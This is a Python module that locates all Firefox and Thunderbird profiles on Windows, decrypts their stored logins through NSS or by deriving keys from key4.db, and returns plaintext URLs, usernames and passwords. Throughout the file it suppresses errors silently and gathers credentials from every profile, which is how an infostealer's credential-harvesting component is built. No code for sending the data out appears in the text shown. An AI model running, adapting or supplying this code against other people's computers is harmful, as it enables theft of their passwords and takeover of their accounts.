import ctypes as ct
import hashlib
import hmac
import json
import os
import sqlite3
import sys
from base64 import b64decode, urlsafe_b64decode
from configparser import ConfigParser

from Crypto.Cipher import AES, DES3
from pyasn1.codec.der.decoder import decode as der_decode

DEFAULT_ENCODING = "utf-8"

OID_PBES2 = "1.2.840.113549.1.5.13"
OID_PBE_3DES = "1.2.840.113549.1.12.5.1.3"
CKA_ID_LOGINS_GCM = bytes.fromhex("A5005A")

class c_char_p_fromstr(ct.c_char_p):
    """ctypes char_p override that handles encoding str to bytes"""
    def from_param(self):
        return self.encode(DEFAULT_ENCODING)

def find_nss_windows():
    """Locate NSS library on Windows for Mozilla apps"""
    nssname = "nss3.dll"
    locations = [
        "",  # Current directory
        os.path.expanduser("~\\AppData\\Local\\Mozilla Firefox"),
        os.path.expanduser("~\\AppData\\Local\\Thunderbird"),
        "C:\\Program Files\\Mozilla Firefox",
        "C:\\Program Files\\Mozilla Thunderbird",
        "C:\\Program Files (x86)\\Mozilla Firefox",
        "C:\\Program Files (x86)\\Mozilla Thunderbird",
    ]

    for loc in locations:
        nsslib = os.path.join(loc, nssname) if loc else nssname
        
        if loc and os.path.isdir(loc):
            os.environ["PATH"] = ";".join([loc, os.environ["PATH"]])
            workdir = os.getcwd()
            os.chdir(loc)

        try:
            nss = ct.CDLL(nsslib)
            return nss
        except OSError:
            pass
        finally:
            if loc and os.path.isdir(loc):
                os.chdir(workdir)

    raise Exception("NSS library not found")

class NSSProxy:
    class SECItem(ct.Structure):
        _fields_ = [
            ("type", ct.c_uint),
            ("data", ct.c_char_p),
            ("len", ct.c_uint),
        ]

        def decode_data(self):
            _bytes = ct.string_at(self.data, self.len)
            return _bytes.decode(DEFAULT_ENCODING)

    class PK11SlotInfo(ct.Structure):
        pass

    def __init__(self):
        self.libnss = find_nss_windows()
        
        SlotInfoPtr = ct.POINTER(self.PK11SlotInfo)
        SECItemPtr = ct.POINTER(self.SECItem)

        self.libnss.NSS_Init.argtypes = [c_char_p_fromstr]
        self.libnss.NSS_Init.restype = ct.c_int
        self.libnss.NSS_Shutdown.argtypes = []
        self.libnss.NSS_Shutdown.restype = ct.c_int
        self.libnss.PK11SDR_Decrypt.argtypes = [SECItemPtr, SECItemPtr, ct.c_void_p]
        self.libnss.PK11SDR_Decrypt.restype = ct.c_int
        self.libnss.SECITEM_ZfreeItem.argtypes = [SECItemPtr, ct.c_int]
        self.libnss.SECITEM_ZfreeItem.restype = None

    def initialize(self, profile_path):
        profile_path = "sql:" + profile_path
        err_status = self.libnss.NSS_Init(profile_path)
        if err_status:
            raise Exception("Failed to initialize NSS")

    def shutdown(self):
        try:
            self.libnss.NSS_Shutdown()
        except:
            pass

    def decrypt(self, data64):
        try:
            data = b64decode(data64)
            inp = self.SECItem(0, data, len(data))
            out = self.SECItem(0, None, 0)
            err_status = self.libnss.PK11SDR_Decrypt(inp, out, None)
            
            try:
                if err_status:
                    return None
                res = out.decode_data()
            finally:
                self.libnss.SECITEM_ZfreeItem(out, 0)
            return res
        except:
            return None

class PrimaryPasswordError(Exception):
    pass

def _sha1(data):
    return hashlib.sha1(data).digest()

def _b64url(data):
    return urlsafe_b64decode(data + "=" * (-len(data) % 4))

def _unpad_pkcs7(data):
    pad = data[-1]
    if 1 <= pad <= 16 and data[-pad:] == bytes([pad]) * pad:
        return data[:-pad]
    return data

def _decrypt_pbe(decoded, password, global_salt):
    algo = str(decoded[0][0])
    if algo == OID_PBES2:
        params = decoded[0][1][0][1]
        entry_salt = params[0].asOctets()
        iterations = int(params[1])
        key_len = int(params[2])
        key = hashlib.pbkdf2_hmac(
            "sha256", _sha1(global_salt + password), entry_salt, iterations, dklen=key_len
        )
        iv = b"\x04\x0e" + decoded[0][1][1][1].asOctets()
        ciphertext = decoded[1].asOctets()
        return AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext)

    if algo == OID_PBE_3DES:
        entry_salt = decoded[0][1][0].asOctets()
        ciphertext = decoded[1].asOctets()
        hp = _sha1(global_salt + password)
        pes = entry_salt + b"\x00" * (20 - len(entry_salt))
        chp = _sha1(hp + entry_salt)
        k1 = hmac.new(chp, pes + entry_salt, hashlib.sha1).digest()
        tk = hmac.new(chp, pes, hashlib.sha1).digest()
        k2 = hmac.new(chp, tk + entry_salt, hashlib.sha1).digest()
        k = k1 + k2
        iv, key = k[-8:], k[:24]
        return DES3.new(key, DES3.MODE_CBC, iv).decrypt(ciphertext)

    raise PrimaryPasswordError(f"Unknown NSS PBE scheme: {algo}")

def load_gcm_key(profile_dir):
    key4 = os.path.join(profile_dir, "key4.db")
    con = sqlite3.connect(f"file:{key4}?mode=ro", uri=True)
    try:
        cur = con.cursor()
        global_salt, item2 = cur.execute(
            "SELECT item1, item2 FROM metaData WHERE id = 'password'"
        ).fetchone()
        check = _decrypt_pbe(der_decode(item2)[0], b"", global_salt)
        if not check.startswith(b"password-check"):
            raise PrimaryPasswordError("Primary password is set or key4.db is invalid")
        row = cur.execute(
            "SELECT a11 FROM nssPrivate WHERE a102 = ?", (CKA_ID_LOGINS_GCM,)
        ).fetchone()
        if row is None:
            raise LookupError("No A5005A key in key4.db")
        raw = _decrypt_pbe(der_decode(row[0])[0], b"", global_salt)
    finally:
        con.close()
    return _unpad_pkcs7(raw)

def decrypt_secfields(gcm_key, sec_fields):
    header, _enc_key, iv, ciphertext, tag = sec_fields.split(".")
    cipher = AES.new(gcm_key, AES.MODE_GCM, nonce=_b64url(iv))
    cipher.update(header.encode("ascii"))
    plaintext = cipher.decrypt_and_verify(_b64url(ciphertext), _b64url(tag))
    return json.loads(plaintext)

def read_logins(profile_dir, gcm_key):
    db = os.path.join(profile_dir, "logins.db")
    results, seen = [], set()
    con = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
    try:
        cur = con.cursor()
        for table in ("loginsL", "loginsM"):
            deleted_filter = " WHERE is_deleted = 0" if table == "loginsL" else ""
            rows = cur.execute(
                f"SELECT guid, origin, secFields FROM {table}{deleted_filter}"
            ).fetchall()
            for guid, origin, sec in rows:
                if guid in seen:
                    continue
                seen.add(guid)
                entry = {"origin": origin}
                try:
                    fields = decrypt_secfields(gcm_key, sec)
                    entry["username"] = fields.get("u", "")
                    entry["password"] = fields.get("p", "")
                except Exception as exc:
                    entry["error"] = str(exc)
                results.append(entry)
    finally:
        con.close()
    return results

def _extract_logins_db(profile_path):
    results = []
    seen_entries = set()
    try:
        gcm_key = load_gcm_key(profile_path)
        for login in read_logins(profile_path, gcm_key):
            if "error" in login:
                continue
            username = login.get("username", "")
            password = login.get("password", "")
            if not username or not password:
                continue
            entry_id = f"{login['origin']}|{username}|{password}"
            if entry_id in seen_entries:
                continue
            seen_entries.add(entry_id)
            results.append({
                'browser': 'Firefox',
                'url': login['origin'],
                'username': username,
                'password': password
            })
    except Exception:
        pass
    return results

class CredentialsManager:
    def __init__(self, profile):
        self.json_db = os.path.join(profile, "logins.json")
        self.sqlite_db = os.path.join(profile, "signons.sqlite")
        self.conn = None
        self.cursor = None

    def get_credentials(self):
        # Try JSON first
        if os.path.isfile(self.json_db):
            yield from self._get_json_credentials()
        # Fallback to SQLite
        elif os.path.isfile(self.sqlite_db):
            yield from self._get_sqlite_credentials()

    def _get_json_credentials(self):
        with open(self.json_db, encoding='utf-8') as fh:
            data = json.load(fh)
            for login in data.get("logins", []):
                try:
                    yield (login["hostname"], login["encryptedUsername"], 
                           login["encryptedPassword"], login["encType"])
                except KeyError:
                    continue

    def _get_sqlite_credentials(self):
        self.conn = sqlite3.connect(self.sqlite_db)
        self.cursor = self.conn.cursor()
        self.cursor.execute("SELECT hostname, encryptedUsername, encryptedPassword, encType FROM moz_logins")
        yield from self.cursor

    def close(self):
        if self.cursor:
            self.cursor.close()
        if self.conn:
            self.conn.close()

def get_mozilla_profiles(app_name):
    """Get all Mozilla app profiles (Firefox or Thunderbird)"""
    if app_name.lower() == 'firefox':
        app_path = os.path.join(os.environ["APPDATA"], "Mozilla", "Firefox")
    else:  # thunderbird
        app_path = os.path.join(os.environ["APPDATA"], "Thunderbird")
    
    profileini = os.path.join(app_path, "profiles.ini")
    profiles = []
    
    if not os.path.isfile(profileini):
        return profiles

    config = ConfigParser()
    config.read(profileini, encoding=DEFAULT_ENCODING)
    
    for section in config.sections():
        if section.startswith("Profile"):
            try:
                profile_path = config.get(section, "Path")
                is_relative = config.getboolean(section, "IsRelative", fallback=True)
                
                if is_relative:
                    full_path = os.path.join(app_path, profile_path)
                else:
                    full_path = profile_path
                
                if os.path.isdir(full_path):
                    profiles.append(full_path)
            except Exception:
                continue
    
    return profiles

def extract_from_profile(profile_path, app_name):
    """Extract passwords from a single Mozilla profile"""
    results = []
    seen_entries = set()  # To avoid duplicates

    if app_name.lower() == 'firefox' and os.path.isfile(os.path.join(profile_path, "logins.db")):
        return _extract_logins_db(profile_path)
    
    try:
        nss = NSSProxy()
        nss.initialize(profile_path)
        
        credentials = CredentialsManager(profile_path)
        
        for url, enc_user, enc_pass, enctype in credentials.get_credentials():
            if enctype:
                username = nss.decrypt(enc_user)
                password = nss.decrypt(enc_pass)
            else:
                username = enc_user
                password = enc_pass
            
            if username and password:
                # Create unique identifier to avoid duplicates
                entry_id = f"{url}|{username}|{password}"
                if entry_id not in seen_entries:
                    seen_entries.add(entry_id)
                    
                    # For Thunderbird, filter email-related entries
                    if app_name.lower() == 'thunderbird':
                        if any(protocol in url.lower() for protocol in ['smtp', 'pop', 'imap', 'mail', '@']):
                            results.append({
                                'browser': 'Thunderbird',
                                'url': url,
                                'username': username,
                                'password': password
                            })
                    else:  # Firefox
                        results.append({
                            'browser': 'Firefox',
                            'url': url,
                            'username': username,
                            'password': password
                        })
        
        credentials.close()
        nss.shutdown()
        
    except Exception:
        pass
    
    return results

def fetch_firefox_passwords():
    """Extract Firefox passwords from all profiles"""
    all_results = []
    profiles = get_mozilla_profiles('firefox')
    
    for profile_path in profiles:
        results = extract_from_profile(profile_path, 'firefox')
        all_results.extend(results)
    
    return all_results

def fetch_thunderbird_passwords():
    """Extract Thunderbird passwords from all profiles"""
    all_results = []
    profiles = get_mozilla_profiles('thunderbird')
    
    for profile_path in profiles:
        results = extract_from_profile(profile_path, 'thunderbird')
        all_results.extend(results)
    
    return all_results
